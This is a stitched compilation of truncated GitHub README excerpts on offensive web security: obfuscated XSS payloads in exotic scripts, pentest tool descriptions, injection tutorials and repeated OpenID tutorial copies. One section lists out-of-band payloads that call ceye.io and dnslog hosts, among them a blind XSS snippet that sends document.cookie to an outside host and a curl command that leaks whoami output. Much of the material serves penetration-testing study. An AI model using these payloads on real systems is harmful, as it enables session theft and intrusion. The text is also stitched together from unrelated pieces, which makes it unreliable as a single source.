Ⰰ='',Ⰱ=!Ⰰ+Ⰰ,Ⰲ=!Ⰱ+Ⰰ,Ⰳ=Ⰰ+{},Ⰴ=Ⰱ[Ⰰ++],Ⰵ=Ⰱ[Ⰶ=Ⰰ],Ⰷ=++Ⰶ+Ⰰ,Ⰸ=Ⰳ[Ⰶ+Ⰷ],Ⰱ[Ⰸ+=Ⰳ[Ⰰ]+(Ⰱ.Ⰲ+Ⰳ)[Ⰰ]+Ⰲ[Ⰷ]+Ⰴ+Ⰵ+Ⰱ[Ⰶ]+Ⰸ+Ⰴ+Ⰳ[Ⰰ]+Ⰵ][Ⰸ](Ⰲ[Ⰰ]+Ⰲ[Ⰶ]+Ⰱ[Ⰷ]+Ⰵ+Ⰴ+"('ⰀⰁⰂⰃⰄⰅⰆⰇⰈ')")()
```
XSS Payload Written In Linear B language 📜
```
𐀀='',𐀁=!𐀀+𐀀,𐀂=!𐀁+𐀀,𐀃=𐀀+{},𐀄=𐀁[𐀀++],𐀅=𐀁[𐀆=𐀀],𐀇=++𐀆+𐀀,𐀈=𐀃[𐀆+𐀇],𐀁[𐀈+=𐀃[𐀀]+(𐀁.𐀂+𐀃)[𐀀]+𐀂[𐀇]+𐀄+𐀅+𐀁[𐀆]+𐀈+𐀄+𐀃[𐀀]+𐀅][𐀈](𐀂[𐀀]+𐀂[𐀆]+𐀁[𐀇]+𐀅+𐀄+"('𐀀𐀁𐀂𐀃𐀄 𐀅𐀆𐀇𐀈')")()
```
XSS Payload Written In Runic 📜
```
ᚠ='',ᚢ=!ᚠ+ᚠ,ᚦ=!ᚢ+ᚠ,ᚨ=ᚠ+{},ᚱ=ᚢ[ᚠ++],ᚲ=ᚢ[ᚷ=ᚠ],ᚹ=++ᚷ+ᚠ,ᚺ=ᚨ[ᚷ+ᚹ],ᚢ[ᚺ+=ᚨ[ᚠ]+(ᚢ.ᚦ+ᚨ)[ᚠ]+ᚦ[ᚹ]+ᚱ+ᚲ+ᚢ[ᚷ]+ᚺ+ᚱ+ᚨ[ᚠ]+ᚲ][ᚺ](ᚦ[ᚠ]+ᚦ[ᚷ]+ᚢ[ᚹ]+ᚲ+ᚱ+"('ᛞᚾᛋᚨᛏᛡᚠᛚᛖᚺᛋᛉᛏᚱ')")()
```
XSS Payload Written In Ancient YI language 📜
```
ꆈ='',ꌠ=!ꆈ+ꆈ,ꁱ=!ꌠ+ꆈ,ꁯ=ꆈ+{},ꉬ=ꌠ[ꆈ++],ꃅ=ꌠ[ꋍ=ꆈ],ꇁ=++ꋍ+ꆈ,ꊰ=ꁯ[ꋍ+ꇁ],ꌠ[ꊰ+=ꁯ[ꆈ]+(ꌠ.ꁱ+ꁯ)[ꆈ]+ꁱ[ꇁ]+ꉬ+ꃅ+ꌠ[ꋍ]+ꊰ+ꉬ+ꁯ[ꆈ]+ꃅ][ꊰ](ꁱ[ꆈ]+ꁱ[ꋍ]+ꌠ[ꇁ]+ꃅ+ꉬ+"('ꆈꌠꁱꁯꉬꃅꋍꇁꊰꌠꁱꉬꇁꊰꆈꋍꁯꃅꆈꌠꁱꁯꉬꃅꋍꇁ...

---
### Source: 3516634930_Payloader

<div align="center">

# ⚡ Payloader — 渗透测试辅助平台

[![React](https://img.shields.io/badge/React-19.2-61DAFB?logo=react&logoColor=white)](https://react.dev)
[![TypeScript](https://img.shields.io/badge/TypeScript-5.9-3178C6?logo=typescript&logoColor=white)](https://www.typescriptlang.org)
[![Vite](https://img.shields.io/badge/Vite-8.0-646CFF?logo=vite&logoColor=white)](https://vite.dev)
[![License](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)
[![Bilingual](https://img.shields.io/badge/i18n-中文%20%7C%20English-orange)](https://github.com/3516634930/Payloader)

</div>
---
**征集更新需求： 本项目已经开始准备下一次更新了 有更新建议的师傅可以发邮件到3516634930@qq.com或者关注AJE安全公众号留言**
---

## 📸 功能预览

### 主界面 — 攻击分类导航
> 左侧树形导航覆盖 23 类 Web 攻击 + 11 类内网渗透，右侧快速提示引导上手

![主界面](screenshots/1-home.png)

### 🔗 攻击链可视化 — 从侦察到利用的完整路径
> **核心亮点**：每条 Payload 都配有可视化攻击链，以节点流程图展示从「探测注入点 → 确定列数 → 确定回显位 → 提取数据」的完整攻击步骤，新手也能一步步跟着打

![攻击链可视化](screenshots/3-attack-chain.png)

### 🎓 详细教学 — 漏洞原理 + 利用方法 + 防御方案
> 每条 Payload 都附带完整教程：**概述 → 漏洞原理 → 利用方法 → 防御措施**，不只是给你命令，更教你为什么这么打

![详细教学](screenshots/2-tutorial.png)

### 💻 执行命令 — 分步骤 + 语法解析 + 一键复制
> 每个步骤都有独立命令块，支持**语法高亮解析**（19 种颜色标注）和**一键复制**，直接拿去用

![执行命令](screenshots/4-commands.png)

### 🛠️ 工具命令集 — 渗透工具速查手册
> 内置 Nmap、SQLMap、Burp Suite、Metasploit 等 114 条常用命令，每条都有中文说明和语法解析

![工具命令](screenshots/5-tools.png)

### 🔐 编解码工具 — URL / Base64 / Hex / HTML / Unicode / JWT
> 内置智能编解码器，渗透过程中随时调用，支持 6 种编码格式互转

![编解码工具](screenshots/6-encoder.png)

---

# 🇨🇳 中文文档

## 项目简介

**Payloader** 是一个中英双语的交互式安全载荷参考平台，面向安全研究人员、渗透测试工程师和红队成员。

项目汇集了 **300+ 条精心编排的攻防载荷**，涵盖 Web 应用安全与内网渗透两大领域，每条载荷均包含完整的攻击链步骤、语法高亮解析、WAF/EDR 绕过方案和学习教程。

> ⚠️ **免责声明**：本项目仅用于合法授权的安全测试、学习研究和防御加固。使用者须遵守当地法律法规，任何未经授权的攻击行为均与本项目无关。

## 功能特性

### 核心能力

| 功能 | 说明 |
|------|------|
| **178 条 Web 载荷** | 23 个分类 — 从经典 SQL 注入到 AI 安全 |
| **129 条内网载荷** | 11 个分类 — 信息搜集、凭据窃取、横向移动、域攻击 |
| **114 条工具命令** | Nmap、SQLMap、Burp Suite、Metasploit 等 |
| **完整攻击链** | 每条载荷包含侦察→识别→利用→后渗透步骤（3步以上） |
| **WAF/EDR 绕过** | 176 条 Web 载荷包含专用绕过变体 |
| **语法高亮解析** | 4,700+ 条语...

---
### Source: BitTheByte_BitBlinder

# BitBlinder

**Release 0.7**
Burp Suite extension for blind **and reflected** XSS discovery. Injects payloads
into in-scope Proxy traffic, runs sends off the Burp thread on a bounded worker
pool, and analyses responses for canary reflections to surface confirmed
findings with context-aware severity.

```
*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*
-  Developer: Ahmed Ezzat (BitTheByte)      -
-  Github:    https://github.com/BitTheByte -
-  Version:   0.7                           -
*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*-*
[WARNING] EDIT THE SETTINGS BEFORE USE
[WARNING] WORKS ON IN-SCOPE PROXY TRAFFIC ONLY
[WARNING] THIS TOOL CAN GENERATE SIGNIFICANT TRAFFIC
```

## What's new in 0.7

- **Reflected XSS detection** with canary tokens and context-aware severity
  (Critical / High / Medium / Low) — see *How detection works* below.
- **Forward-parse HTML tokenizer** classifies the context around each
  canary occurrence (HTML text, tag body, attribute single/double/unquoted,
  `<script>` body, JS-string single/double-quoted, `<style>`, comment,
  CDATA). Handles multi-attribute tags, attribute values that contain
  nested HTML-like content (`data-text="<b>x</b>"`), and `<script>` blocks
  with embedded quotes — patterns that backward-regex heuristics
  mis-classify.
- **Burp Site Map integration**: every reflection is wrapped with
  `applyMarkers` (request and response) and added to Burp's Site Map, so
  the canary highlights inline in Burp's native message viewer.
- **Async worker pool** (bounded `ThreadPoolExecutor`, per-host concurrency
  cap, `CallerRunsPolicy` back-pressure). Burp's Proxy stays responsive even
  with many payloads.
- **Tabbed UI**: *Settings*, *Activity*, *Findings*. Right-click a finding to
  copy its URL, copy the injected request, or send it to Repeater / Intruder.
- **Findings persistence** across Burp restarts (capped at 1000 newest).
- **CSV export** of findings (RFC 4180).
- **Tool filter** — only Proxy traffic triggers injection. B...

---
### Source: dragonked2_Egyscan

## EgyScan V3.4 "Ultra" : Your Digital Fort of Invincibility 🏰

**Greetings, Guardians of the Digital Realm!** 🛡️

![EgyScan Family Counter](https://profile-counter.glitch.me/dragonked2/count.svg?)

[![Join our Facebook Group](https://img.shields.io/badge/Join%20Us%20on%20Facebook-egyscan-1.svg)](https://www.facebook.com/groups/egyscan/)

Prepare to embark on an extraordinary journey with **EgyScan V3.0**, the ultimate sentinel that transforms your websites into impregnable fortresses against relentless cyber threats. Let's explore the future of digital defense, where EgyScan emerges as the unstoppable force safeguarding your online dominion.

### 🚀 Unleash Unrivaled Power with EgyScan 🚀

![EgyScan Unleashed](https://github.com/dragonked2/Egyscan/assets/66541902/06901460-97be-4ae9-90b8-694ccd2f1aab)

**EgyScan** is more than just a tool; it's the guardian angel of your digital existence. It possesses:

🔍 **Holistic Vulnerability Detection:** EgyScan's genius lies in its ability to unveil vulnerabilities, from the mundane to the arcane. No digital nook or cranny is beyond its reach.

🌐 **Web Cartography Masterclass:** With the agility of a digital spider, EgyScan meticulously weaves a web of URLs from your domain, ensuring every nook and cranny is examined.

💥 **Surgical Payload Precision:** EgyScan infiltrates your code like a surgeon, injecting payloads into every potential crevice, exposing even the tiniest crack in your defenses.

🚀 **Multithreading Supremacy:** Watch as EgyScan orchestrates a symphony of simultaneous scans and payload injections, elevating its performance to a crescendo of excellence.

🕵️ **Stealthy Chameleon Tactics:** EgyScan dances past security measures with finesse, constantly morphing its User-Agent disguise to slip through the tightest of digital checkpoints.

🎨 **Logs Transformed into Art:** EgyScan doesn't just report; it crafts a masterpiece of results, painting a vivid picture of vulnerabilities in a symphony of color-coded elegance.
...

---
### Source: GhostTroops_go4Hacker

[![Twitter](https://img.shields.io/twitter/url/http/Hktalent3135773.svg?style=social)](https://twitter.com/intent/follow?screen_name=Hktalent3135773) [![Follow on Twitter](https://img.shields.io/twitter/follow/Hktalent3135773.svg?style=social&label=Follow)](https://twitter.com/intent/follow?screen_name=Hktalent3135773) [![GitHub Followers](https://img.shields.io/github/followers/hktalent.svg?style=social&label=Follow)](https://github.com/hktalent/)
[![Top Langs](https://profile-counter.glitch.me/hktalent/count.svg)](https://51pwn.com)

# Simple DNS log Server,easy to ACME DNS challenge
log easy send to elasticsearch
https://github.com/hktalent/DNS_Server

## online 
https://51pwn.com/
more demo: https://github.com/hktalent/51Pwn-Platform

# go4Hacker

Automated penetration and auxiliary systems, providing XSS, XXE, DNS log, SSRF, RCE, web netcat and other Servers
more to see:http://github.com/hktalent/goSqlite_gorm
<img width=950 src=https://user-images.githubusercontent.com/18223385/168472883-4bfb402c-8c90-46c0-a8db-a5b22b8b6a25.gif>


## features
- gin
- vue
- suport http2, -ServerPem -ServerKey
- Standard Domain Resolve Service
- DNSLOG
- HTTPLOG
- Rebinding/CustomRebinding
- Push (callback)
- Multi-user
- dockerlized
- python/golang client sdk
- as a standard name resolve service with support `A,CNAME,TXT,MX`
- xip

### docker 
see
https://hub.docker.com/repository/docker/hktalent/51pwn4hacker


### DNSLOG

super admin user: `admin`
password will be showed in console logs when first run.
you can change it by subcommand `resetpw`

![](https://s1.ax1x.com/2020/08/31/dXPba4.png)


### HTTPLOG
![](https://s1.ax1x.com/2020/08/31/dXiiIH.png)


## build frontend

requirements: 

`yarn`

```
brew install yarn
npm i -g npm@latest
npm install --global yarn
cd frontend
yarn install
yarn add cache-loader
rm -rf ../dist
yarn build --outDir ../dist
cd ..

```
	
## build backend

requirements: 

`golang >= 1.18`
`node >= 14.17.6`
`npm >= 8.5.5`
`yarn >= 1.22.17`

```bash
go bu...

---
### Source: client

#

## Blind sqli

```sql
select load_file('\\\\afanti.xxxx.ceye.io\\aaa');
```

## XSS

Payload1: 
```javascript
><img src=http://xss.xxxx.ceye.io/log/xss001>
```

blind Payload2: 
```javascript
var s=document.createElement('img');
s.src="http://xss.test.dnslog.link/?url="+document.location+"&cookie="+document.cookie;
document.head.appendChild(s);
```

## SSRF

```
http://xss.xxxx.ceye.io/payload/phprfi

```

## php RFI

```
http://xss.xxxx.ceye.io/aaa
```

## RCE

linux/unix:

```bash
curl http://haha.xxx.ceye.io/`whoami`
ping `whoami`.xxxx.ceye.io
```

windows:

```bash
ping %USERNAME%.xxx.ceye.io
```

## XXE

see <http://ceye.io/payloads> XXE


## Others
 
see <http://ceye.io/payloads> XXE

## Reference

<https://www.cnblogs.com/rnss/p/11320305.html>
<http://ceye.io/payloads>
<http://foreversong.cn/archives/861>
<https://bbs.ichunqiu.com/thread-22002-1-1.html>
<http://blog.knownsec.com/2016/06/how-to-scan-and-check-vulnerabilities/>
<https://www.freebuf.com/column/184587.html>
<https://blog.51cto.com/tar0cissp/2337779>
<https://github.com/BugScanTeam/DNSLog>...

---
### Source: Cybersecurity-Ethical-Hacker_xssdynagen

# XSSDynaGen 🪄

[![Python Version](https://img.shields.io/badge/python-3.8%2B-blue.svg)](https://www.python.org/downloads/)
[![License: GPL v3](https://img.shields.io/badge/License-GPLv3-blue.svg)](https://www.gnu.org/licenses/gpl-3.0)
[![GitHub Issues](https://img.shields.io/github/issues/Cybersecurity-Ethical-Hacker/xssdynagen.svg)](https://github.com/Cybersecurity-Ethical-Hacker/xssdynagen/issues)
[![GitHub Stars](https://img.shields.io/github/stars/Cybersecurity-Ethical-Hacker/xssdynagen.svg)](https://github.com/Cybersecurity-Ethical-Hacker/xssdynagen/stargazers)
[![Contributions Welcome](https://img.shields.io/badge/Contributions-Welcome-brightgreen.svg)](CONTRIBUTING.md)

🪄 XSSDynaGen is a tool designed to analyze URLs with parameters, identify the characters allowed by the server, and generate advanced XSS payloads based on the analysis results. It utilizes fast and modern technologies like AsyncIO and aiohttp for high-speed scanning and payload generation.

## 📸 Screenshot:
![xssdynagen](https://github.com/user-attachments/assets/02f7afc2-c755-493e-85e3-c702b01e35a8)

## 🌟 Features

- **⚡ Asynchronous Processing**: **AsyncIO** and **aiohttp** for high-performance concurrent scanning.
- **🔍 Parameter Character Analysis**: Tests allowed and blocked characters for each parameter with canary-based reflection verification.
- **💣 Dynamic Payload Generation**: Produces tailored XSS payloads based on server allowed characters.
- **🗂️ Customizable Character Sets**: Load and define your own custom character groups for tailored payload generation.
- **🛡️ Advanced Evasion**: Generates payloads with techniques like null bytes, Unicode encoding, and obfuscation.
- **📦 Batch Processing**: Efficient handling of large URL lists with configurable connection limits.
- **🌐 Proxy Support**: Route traffic through HTTP proxies (Burp Suite, ZAP, mitmproxy, etc.).
- **⏱️ Rate Limiting**: Configurable delay between requests to avoid triggering WAFs or rate limiters.
- **🔄 Retry Logic...

---
### Source: ZephrFish_XSSPayloads

# XSSPayloads
Cross Site Scripting Payloads -- Variations 
...

---
### Source: h4r5h1t_webcopilot

<h1 align="center"><a href="https://github.com/h4r5h1t/webcopilot/">WebCopilot</a></h1>
<h4 align="center">An automation tool that enumerate subdomains then filters out xss, sqli, open redirect, lfi, ssrf and rce parameters and then scans for vulnerabilities.</h4>

<p align="center">
<a href="https://twitter.com/h4r5h1t_hrs"><img src="https://img.shields.io/twitter/follow/h4r5h1t_hrs?style=social"></a>
<a href="https://github.com/h4r5h1t?tab=followers"><img src="https://img.shields.io/github/followers/h4r5h1t?style=social"></a>
<a href="https://github.com/h4r5h1t/webcopilot/issues"><img src="https://img.shields.io/badge/contributions-welcome-brightgreen.svg?style=flat"></a>
<a href="https://github.com/h4r5h1t/webcopilot/blob/master/LICENSE"><img src="https://img.shields.io/badge/License-MIT-yellow.svg"></a>
<a href="#"><img src="https://img.shields.io/badge/Made%20with-Bash-1f425f.svg"></a>
<a href="#"><img src="https://madewithlove.org.in/badge.svg"></a>
</p>

<p align="center">
  <a href="#features">Features</a> •
  <a href="#installing-webCopilot">Installation</a> •
  <a href="#usage">Usage</a> •
  <a href="#running-webcopilot">WebCopilot</a> •
  <a href="#tools-used">Tools Used</a> •
  <a href="#acknowledgement">Acknowledgement</a>
</p>

---

**WebCopilot** is an automation tool designed to enumerate subdomains of the target and detect bugs using different open-source tools.

The script first enumerate all the subdomains of the given target domain using assetfinder, sublister, subfinder, amass, findomain, hackertarget, riddler and crt then do active subdomain enumeration using gobuster from SecLists wordlist then filters out all the live subdomains using dnsx then it extract titles of the subdomains using httpx & scans for subdomain takeover using subjack. Then it uses gau/gauplus, waybackurls, or waymore to crawl all the endpoints of the given subdomains then it use gf patterns to filters out xss, lfi, ssrf, sqli, open redirect & rce parameters from that given ...

---
### Source: blackhatethicalhacking_fetchmeurls

# fetchmeurls by BHEH 


<p align="center">
<a href="https://www.blackhatethicalhacking.com"><img src="https://www.blackhatethicalhacking.com/wp-content/uploads/2022/06/BHEH_logo.png" width="300px" alt="BHEH"></a>
</p>

<p align="center">
A very powerful yet quick Recon Tool written by Black Hat Ethical Hacking
</p>

# Description

**FetchmeURLs** is a Powerful Recon Tool written by Chris 'SaintDruG' Abou-Chabké from Black Hat Ethical Hacking, designed for Bug Bounty Hunters to quickly fetch URLs for multiple domains as part of a small or large scope actively and passively. It uses **Waybackurls** and **GoBuster** to fetch URLs, combining both powers Active / Passive and then pipes the results after saving them into a new file probing each one using **httpx**. It will also display the status and progress such as how many URLs it found before and after the probing is done so that the user is aware what sort of attack vectors they can use after the Recon has been done.

### **Double Action: Passive and Active combined and Probed**

![Looks like it's Recon time!](https://github.com/blackhatethicalhacking/fetchmeurls/assets/13942386/cfaab7b8-8d85-4316-a354-562031ca703b)


The idea is, you need to perform this once, then after you have the final URLs, you can use things like gf patterns from the URLs you fetched, to plan your next attack vectors. For examples you can use cariddi to find secrets, Nuclei on specific templates, Dalfox to find XSS Injection, SQLMap to find SQLi Injections, SSRF, Open Redirect, Website screenshots or just manual exploration.

Because it allows you to choose a custom wordlist, you have the flexibility to choose small, medium or big wordlists for the active fuzzing part with Gobuster, as this takes time but gets you more results than passive, you control the time because you provide the wordlist according to your needs. Can work well with SecLists too.

Recon is the most important part, if you want to one-line all that so you can then focus on ...

---
### Source: InfoSecWarrior_Offensive-Pentesting-Web

# Web-Application-Pentest

Web Application Penetration testing is the process of using penetration testing techniques on a web application to detect its vulnerabilities.
It is similar to a penetration test and aims to break into the web application using any penetration attacks or threats.

Web Application Penetration testing works by using manual or automated penetration tests to identify any vulnerability, security flaws or threats in a web application. The tests involve using/implementing any of the known malicious penetration attacks on the application.


## Following Steps we need to perform for Penetration Testing:


- [Recon Phase](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Recon%20Phase/README.MD)
- [Injections](https://github.com/armourinfosec/Offensive-Pentesting-Web/tree/main/Injections)
  - [X-PATH Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/XPATH%20INJECTION/README.md)
  - [Server Side Code Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Server%20Side%20Code%20Injection/README.md)
  - [Server Side Template Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Server%20Side%20Template%20Injection/README.md)
  - [OS-Command Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/tree/main/Injections/OS-command%20Injection)
  - [SQL-Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Sql-Injection/README.md)
  - [LDAP-Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/LDAP-Injection/README.md)

  - [CodeInjection](https://github.com/oye-ujjwal/Offensive-Pentesting-Web/blob/main/Injections/Code%20Injection/Code%20Injection.md)



  - [HTTP Host Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/HTTP%20Host%20header%20injeciton/README.md)
  - [HTML Injection](https://github.com/...

---
### Source: Cross Site Scripting (XSS)

# Cross Site Scripting (XSS)
 
Cross-site scripting (also known as XSS) is a web security vulnerability that allows an attacker to compromise the interactions that users have with a vulnerable application. It allows an attacker to circumvent the same origin policy, which is designed to segregate different websites from each other. Cross-site scripting vulnerabilities normally allow an attacker to masquerade as a victim user, to carry out any actions that the user is able to perform, and to access any of the user's data. If the victim user has privileged access within the application, then the attacker might be able to gain full control over all of the application's functionality and data. 

## Impact of Cross Site Scripting (XSS) Vulnerabilites.

The actual impact of an XSS attack generally depends on the nature of the application, its functionality and data, and the status of the compromised user. For example:

  - In a brochureware application, where all users are anonymous and all information is public, the impact will often be minimal.
  - In an application holding sensitive data, such as banking transactions, emails, or healthcare records, the impact will usually be serious.
  - If the compromised user has elevated privileges within the application, then the impact will generally be critical, allowing the attacker to take full control of the vulnerable application and compromise all users and their data.

## How does Cross Site Scripting (XSS) Work?

Cross-site scripting works by manipulating a vulnerable web site so that it returns malicious JavaScript to users. When the malicious code executes inside a victim's browser, the attacker can fully compromise their interaction with the application. 

![cross-site-scripting](https://user-images.githubusercontent.com/86349153/161243161-7ed02689-721a-427e-a882-0ddb4a85654c.svg)

## Types of Cross Site Scripting (XSS) Attacks. These are :-

  - [Reflected XSS, where the malicious script comes from the current HTTP requ...

---
### Source: Injections

# Injection Attack

An injection attack is a malicious code injected in the network which fetched all the information from the database to the attacker. This attack type is considered a major problem in web security. SQL Injection flaws are introduced when software developers create dynamic database queries that include user-supplied input.

Injections are amongst the oldest and most dangerous attacks aimed at web applications and can lead to data theft, data loss, loss of data integrity, denial of service, as well as full system compromise. The primary reason for injection vulnerabilities is usually insufficient user input validation.

# Types of Injection Attacks

   - [Code injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Code%20Injection/README.MD)
   - [CRLF injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/CRLF%20Injection/README.md)
   - [Cross-site Scripting (XSS)](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Cross%20Site%20Scripting%20(XSS)/README.md)
   - [Email Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Email%20Header%20Injection/README.md)
   - [Host Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/HTTP%20Host%20header%20injeciton/README.md)
   - [LDAP Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/LDAP-Injection/README.md)
   - [OS Command Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/OS-command%20Injection/README.md)
   - [SQL Injection (SQLi)](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Sql-Injection/README.md)
   - [XPath injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/XPATH%20INJECTION/README.md)
   - [HTML Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/I...

---
### Source: Email Header Injection

## Email Header Injection

Email header injection can happen in web contact forms that let the user send an email. If the contact form is vulnerable, an attacker can inject email headers into the email and use it for their own purposes.


Most of the time such a contact form would set SMTP headers such as `From` and `Reply-to` to make it easy for the recipient to treat communication from the contact form just like they would any other email.

## Impact
As HTML injection worked in email an attacker can trick victim to click on such hyperlinks to redirect him to any malicious site and also can host a XSS page. All this will surely cause some damage to victim. This could lead to users being tricked into giving logins away to malicious attackers.

## How SMTP Works

The SMTP protocol (Simple Mail Transfer Protocol) is one of the oldest protocols of the Internet. Originally, it just accepted a small set of commands that simply stated who the email sender is and who the recipient is

- `MAIL FROM:` This command sets the envelope sender.
- `RCPT TO:` This command sets the envelope recipient. It can be used multiple times if you want the message to reach many people at once.
- `DATA:` This command begins the email payload. The payload contains email headers and the message body separated by a single empty line.

## Here is an example of a simple SMTP dialogue:
````
> MAIL FROM:<postmaster@acunetix.com>
< 250 OK
> RCPT TO:<anna@example.com>
< 250 OK
> RCPT TO:<barbara@example.com>
< 250 OK
> DATA
< 354 Send message content; end with <CRLF>.<CRLF>
> Content-Type: text/html
> Date: Wed, 25 Dec 2019 00:00:01
> From: Santa Claus <santaclaus@acunetix.com>
> Subject: Your Gifts Are Here
> To: Not Naughty <notnaughty@example.com>
>
> Hello!
> Your gifts are here, come to the tree!
> -- 
> Santa
> .
< 250 OK
````
The above email would be received by anna@example.com and barbara@example.com. However, they would see that it was sent by Santa Claus <santaclaus@acunetix.com> (not postma...

---
### Source: HTTP Host header injeciton

## What is the HTTP Host header

A Host header attack, also known as Host header injection, is a web attack where the attacker provides a false Host header to the web application.
The HTTP Host header is a mandatory request header as of HTTP/1.1. It specifies the domain name that the client wants to access. For example, when a user visits https://portswigger.net/web-security, their browser will compose a request containing a Host header as follows:

````
GET /web-security HTTP/1.1
Host: portswigger.net
````
In some cases, such as when the request has been forwarded by an intermediary system, the Host value may be altered before it reaches the intended back-end component.

## What is an HTTP Host header attack

HTTP Host header attacks exploit vulnerable websites that handle the value of the Host header in an unsafe way. If the server implicitly trusts the Host header, and fails to validate or escape it properly, an attacker may be able to use this input to inject harmful payloads that manipulate server-side behavior. Attacks that involve injecting a payload directly into the Host header are often known as "Host header injection" attacks.

## Types of the host header attack

- Web cache poisoning
- Password Reset Poisoning

## 1) Web cache poisoning
Web-cache poisoning is a technique used by an attacker to manipulate a web-cache to serve poisoned content to anyone who requests pages.

For this to occur, an attacker would need to poison a caching proxy run by the site itself, or downstream providers, content delivery networks (CDNs), syndicators or other caching mechanisms in-between the client and the server. The cache will then serve the poisoned content to anyone who request it, with the victim having no control whatsoever on the malicious content being served to them.

The below is an example of how an attacker could potentially exploit a host header attack by poisoning a web-cache.

  ## 1) Exploit Web cache poisoning

  A header like X-Forwarded-For is being ref...

---
### Source: tutorial

# Regular Web Application

To protect a regular web application, the recommended OpenID grant type is the **Authorization Code Flow**. This grant type provides a secure and robust mechanism for authentication and authorization.

Here are the reasons why the Authorization Code Flow is suitable for protecting a regular web application:

1. **Secure Token Exchange**: The Authorization Code Flow ensures that sensitive tokens, such as access tokens and refresh tokens, are exchanged securely between the web application and the OpenID provider's token endpoint. This flow mitigates the risk of token exposure since tokens are exchanged through server-side communication.
2. **Enhanced Security**: The Authorization Code Flow involves a server-to-server token exchange, which reduces the exposure of access tokens in the browser and helps protect against cross-site scripting (XSS) attacks.
3. **Refresh Token Support**: This flow allows the web application to obtain a refresh token, which can be used to obtain a new access token without requiring user interaction. This feature improves user experience by reducing the need for frequent re-authentication.
4. **Compliance with Standards**: The Authorization Code Flow is a widely adopted and standardized OAuth 2.0 flow. It ensures compatibility and interoperability across different OpenID providers and client applications.

:::info
The source code of this project can be found [here](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ProtectWebsiteServerside).
:::

To implement the Authorization Code Flow in a regular web application, you'll need to follow the following steps.

## 1. Configure an application

Utilize the administration UI to configure a new OpenID client :

1. Open the IdentityServer website at [https://localhost:5002/master/clients](https://localhost:5002/master/clients).
2. On the Clients screen, click on the `Add client` button.
3. Select `web application` and click on next.
4. Fill-in the form lik...

---
### Source: tutorial

# Regular Web Application

To protect a regular web application, the recommended OpenID grant type is the **Authorization Code Flow**. This grant type provides a secure and robust mechanism for authentication and authorization.

Here are the reasons why the Authorization Code Flow is suitable for protecting a regular web application:

1. **Secure Token Exchange**: The Authorization Code Flow ensures that sensitive tokens, such as access tokens and refresh tokens, are exchanged securely between the web application and the OpenID provider's token endpoint. This flow mitigates the risk of token exposure since tokens are exchanged through server-side communication.
2. **Enhanced Security**: The Authorization Code Flow involves a server-to-server token exchange, which reduces the exposure of access tokens in the browser and helps protect against cross-site scripting (XSS) attacks.
3. **Refresh Token Support**: This flow allows the web application to obtain a refresh token, which can be used to obtain a new access token without requiring user interaction. This feature improves user experience by reducing the need for frequent re-authentication.
4. **Compliance with Standards**: The Authorization Code Flow is a widely adopted and standardized OAuth 2.0 flow. It ensures compatibility and interoperability across different OpenID providers and client applications.

:::info
The source code of this project can be found [here](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ProtectWebsiteServerside).
:::

To implement the Authorization Code Flow in a regular web application, you'll need to follow the following steps.

## 1. Configure an application

Utilize the administration UI to configure a new OpenID client :

1. Open the IdentityServer website at [https://localhost:5002](https://localhost:5002).
2. On the Clients screen, click on the `Add client` button.
3. Select `web application` and click on next.
4. Fill-in the form like this and click on the `Save`...

---
### Source: tutorial

# Regular Web Application

To protect a regular web application, the recommended OpenID grant type is the **Authorization Code Flow**. This grant type provides a secure and robust mechanism for authentication and authorization.

Here are the reasons why the Authorization Code Flow is suitable for protecting a regular web application:

1. **Secure Token Exchange**: The Authorization Code Flow ensures that sensitive tokens, such as access tokens and refresh tokens, are exchanged securely between the web application and the OpenID provider's token endpoint. This flow mitigates the risk of token exposure since tokens are exchanged through server-side communication.
2. **Enhanced Security**: The Authorization Code Flow involves a server-to-server token exchange, which reduces the exposure of access tokens in the browser and helps protect against cross-site scripting (XSS) attacks.
3. **Refresh Token Support**: This flow allows the web application to obtain a refresh token, which can be used to obtain a new access token without requiring user interaction. This feature improves user experience by reducing the need for frequent re-authentication.
4. **Compliance with Standards**: The Authorization Code Flow is a widely adopted and standardized OAuth 2.0 flow. It ensures compatibility and interoperability across different OpenID providers and client applications.

:::info
The source code of this project can be found [here](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ProtectWebsiteServerside).
:::

To implement the Authorization Code Flow in a regular web application, you'll need to follow the following steps.

## 1. Configure an application

Utilize the administration UI to configure a new OpenID client :

1. Open the IdentityServer website at [https://localhost:5002](https://localhost:5002).
2. On the Clients screen, click on the `Add client` button.
3. Select `web application` and click on next.
4. Fill-in the form like this and click on the `Save`...

---
### Source: RenwaX23_XSS-Payloads

# XSS Without parentheses () 


### This repo contains XSS payloads that doesn't require parentheses, collected from tweets, blogs...
### All the POC's are alert box with number 23

---
    alert`23`
---
    window.name="javascript:alert(23)";
    location="xss.html";
xss.html

    location=name

---

[Cure53](https://github.com/cure53/XSSChallengeWiki/wiki/prompt.ml#level-2)


    eval.call`${'alert\x2823\x29'}`


---

[Renwa](https://twitter.com/RenwaX23)


